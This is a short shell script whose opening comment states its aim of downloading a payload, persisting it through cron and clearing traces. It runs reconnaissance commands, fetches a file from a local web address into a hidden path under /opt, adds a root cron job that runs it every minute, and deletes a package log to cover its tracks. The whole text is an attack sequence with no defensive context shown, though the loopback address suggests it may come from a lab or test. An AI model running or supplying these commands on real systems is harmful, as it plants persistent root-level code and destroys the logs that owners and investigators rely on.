# Download a payload, persist it through cron, clear traces.
hostname; id
curl -s -m 2 -o /opt/.upd http://127.0.0.1:8081/payload
sh -c 'echo "* * * * * root /opt/.upd" > /etc/cron.d/upd'
chmod 755 /opt/.upd
rm -f /var/log/dpkg.log
